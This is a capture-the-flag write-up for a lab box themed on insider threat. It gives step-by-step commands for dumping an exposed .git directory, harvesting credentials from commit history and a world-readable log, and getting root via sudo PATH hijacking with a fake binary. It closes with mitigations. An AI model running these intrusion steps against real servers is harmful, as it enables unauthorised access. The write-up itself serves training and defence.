# InsiderThreat CTF - Complete Writeup

**Author:** [Vinícius Hofman]  
**Email:** [hoffmanndevsecops@gmail.com]  
**Date:** February 2025  
**Difficulty:** Easy-Medium  
**Theme:** Insider Threat / Corporate Espionage  

---

## Overview

InsiderThreat simulates a realistic corporate security scenario where a disgruntled employee (codename "Shadow") recently left SecureTech Corp. Management suspects he may have intentionally left security vulnerabilities and backdoors in the internal development server.

**Mission:** Assess the security posture and achieve root access.

---

## Reconnaissance

### Port Scan
```bash
nmap -sV -sC TARGET_IP
```

**Results:**
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.52
```

---

### Web Enumeration

**Browse to:**
```
http://TARGET_IP
```

**Finding:** SecureTech Corp internal development portal

**Check for common exposures:**
```bash
curl http://TARGET_IP/.git/config
```

**🔓 DISCOVERY:** `.git/` directory is publicly accessible!

---

## Foothold - Git Repository Exposure

### Vulnerability: CWE-200 (Information Exposure)

The web server exposes the `.git/` directory, allowing access to complete repository history including deleted files.

---

### Exploitation

**Verify Git exposure:**
```bash
curl http://TARGET_IP/.git/config
```

**Download repository:**

**Method 1 - wget (Linux/Kali):**
```bash
wget -r --no-parent http://TARGET_IP/.git/
cd TARGET_IP
git checkout -- .
```

**Method 2 - git-dumper:**
```bash
pip install git-dumper
git-dumper http://TARGET_IP/.git/ dumped
cd dumped
```

---

### Extract Credentials

**View commit history:**
```bash
git log
```

**Output:**
```
commit abc789... Remove credentials.txt - shouldn't have committed this!
commit def456... Add credentials file for team reference  
commit ghi123... Initial commit - homepage setup
```

---

**Extract deleted file:**
```bash
git show HEAD~1
```

**OR:**
```bash
git show def456
```

**Credentials found:**
```
Username: developer
Password: DevTest2026!

Username: alice
Password: Wonderland2024!
```

---

### Initial Access
```bash
ssh developer@TARGET_IP
Password: DevTest2026!
```

**✅ Foothold achieved!**

---

## Lateral Movement - Slack Logs Analysis

### Vulnerability: CWE-256 (Plaintext Password Storage)

Internal communication logs contain credentials in plaintext with weak file permissions.

---

### Discovery

**Enumerate system:**
```bash
cat /home/developer/TODO.txt
cat /home/developer/.personal/notes.txt
```

**Hints found:**
- References to chat logs
- Mentions of alice's password never being changed
- Insecure log storage

---

**Search for logs:**
```bash
ls -la /var/log/securetech/
```

**Found:**
```
-rw-r--r-- 1 root root 2847 /var/log/securetech/chat_backup.log
```

**Permissions `644` = readable by all users!**

---

### Extract Password
```bash
cat /var/log/securetech/chat_backup.log
```

**Relevant excerpt:**
```
[2024-01-10 14:35] admin: Sure thing. Temporary password is "Wonderland2024!"
```

---

### Lateral Movement
```bash
su alice
Password: Wonderland2024!
```

**✅ Now operating as alice!**

---

## Privilege Escalation - Sudo + PATH Hijacking

### Vulnerabilities: CWE-250 + CWE-426

Insecure sudo configuration combined with missing absolute paths in privileged script.

---

### Enumeration
```bash
sudo -l
```

**Output:**
```
User alice may run the following commands:
    (root) NOPASSWD: /opt/deploy.sh
```

---

### Analyze Script
```bash
cat /opt/deploy.sh
```

**Vulnerable line:**
```bash
backup_tool  # ⚠️ No absolute path!
```

---

### Exploitation - PATH Hijacking

**Create malicious binary:**
```bash
cd /tmp
cat > backup_tool << 'EOF'
#!/bin/bash
/bin/bash
EOF

chmod +x backup_tool
```

---

**Hijack PATH:**
```bash
export PATH=/tmp:$PATH
```

---

**Execute privileged script:**
```bash
sudo /opt/deploy.sh
```

**Result:**
```
root@securetech-internal:/tmp#
```

**✅ ROOT SHELL OBTAINED!**

---

### Verify
```bash
whoami  # root
id      # uid=0(root)
```

---

## Flag Capture
```bash
cat /root/flag.txt
```

**Flag:** `HTB{1ns1d3r_thr34ts_4r3_th3_r34l_d4ng3r_2024}`

---

## Attack Path Summary
```
[1] Foothold
    → Git repository exposed at /.git/
    → Credentials in commit history
    → SSH access as developer

[2] Lateral Movement  
    → Slack logs in /var/log/securetech/
    → alice's password in plaintext
    → Privilege escalation via su

[3] Root Escalation
    → Sudo misconfiguration for alice
    → PATH hijacking in /opt/deploy.sh
    → Root shell obtained
```

---

## Vulnerabilities

| ID | Type | Severity | CWE |
|----|------|----------|-----|
| 1 | Git Repository Exposure | HIGH | CWE-200 |
| 2 | Credentials in Version Control | CRITICAL | CWE-798 |
| 3 | Plaintext Password Storage | HIGH | CWE-256 |
| 4 | Untrusted Search Path | CRITICAL | CWE-426 |
| 5 | Excessive Sudo Privileges | HIGH | CWE-250 |

---

## Mitigation Recommendations

### 1. Git Repository Exposure

**Apache configuration:**
```apache
<DirectoryMatch "^/.*/\.git/">
    Require all denied
</DirectoryMatch>
```

**Nginx configuration:**
```nginx
location ~ /\.git {
    deny all;
    return 404;
}
```

---

### 2. Secrets in Version Control

**Prevention:**
- Never commit credentials
- Use environment variables
- Implement pre-commit hooks (detect-secrets, git-secrets)
- Use secret managers (Vault, AWS Secrets Manager)

**If already committed:**
```bash
# Rotate ALL credentials immediately
# Remove from history with BFG Repo-Cleaner
bfg --replace-text passwords.txt repo.git
git push --force
```

---

### 3. Secure Log Management

**File permissions:**
```bash
chmod 600 /var/log/sensitive/*.log
chown root:adm /var/log/sensitive/*.log
```

**Never log:**
- Passwords
- API tokens
- PII (Personally Identifiable Information)

**Encryption:**
```bash
gpg --encrypt --recipient admin@company.com sensitive.log
```

---

### 4. Secure Sudo Configuration

**Use absolute paths:**

**Before (Vulnerable):**
```bash
backup_tool
```

**After (Secure):**
```bash
/usr/local/bin/backup_tool
```

**Sudoers hardening:**
```
Defaults    env_reset
Defaults    secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
alice ALL=(root) /opt/deploy.sh  # Require password
```

---

### 5. Script Hardening

**Secure template:**
```bash
#!/bin/bash
set -euo pipefail

# Absolute paths
BACKUP_TOOL="/usr/local/bin/backup_tool"

# Validate
if [[ ! -x "$BACKUP_TOOL" ]]; then
    echo "Error: Tool not found" >&2
    exit 1
fi

# Execute
"$BACKUP_TOOL" --validate
```

---

## Tools Used

- `nmap` - Port scanning
- `curl` - HTTP requests
- `wget` / `git-dumper` - Git repository extraction
- `git` - Version control analysis
- `ssh` - Remote access
- Standard Linux utilities

---

## References

- OWASP Top 10: https://owasp.org/www-project-top-ten/
- CWE Top 25: https://cwe.mitre.org/top25/
- Git-dumper: https://github.com/arthaud/git-dumper
- MITRE ATT&CK: https://attack.mitre.org/

---

## Lessons Learned

1. **Git hygiene:** Never commit secrets; history is permanent
2. **Least privilege:** Minimize sudo permissions
3. **Defense in depth:** Multiple security layers prevent compromise
4. **Insider threats:** Disgruntled employees can intentionally leave backdoors
5. **Secure coding:** Use absolute paths in privileged scripts

---

**Created by:** [Vinícius Hofman]  
**For:** Hackerin - CTF Challenge  
**Contact:** [hoffmanndevsecops@gmail.com]

---

*"Security through obscurity is not security at all." - Shadow*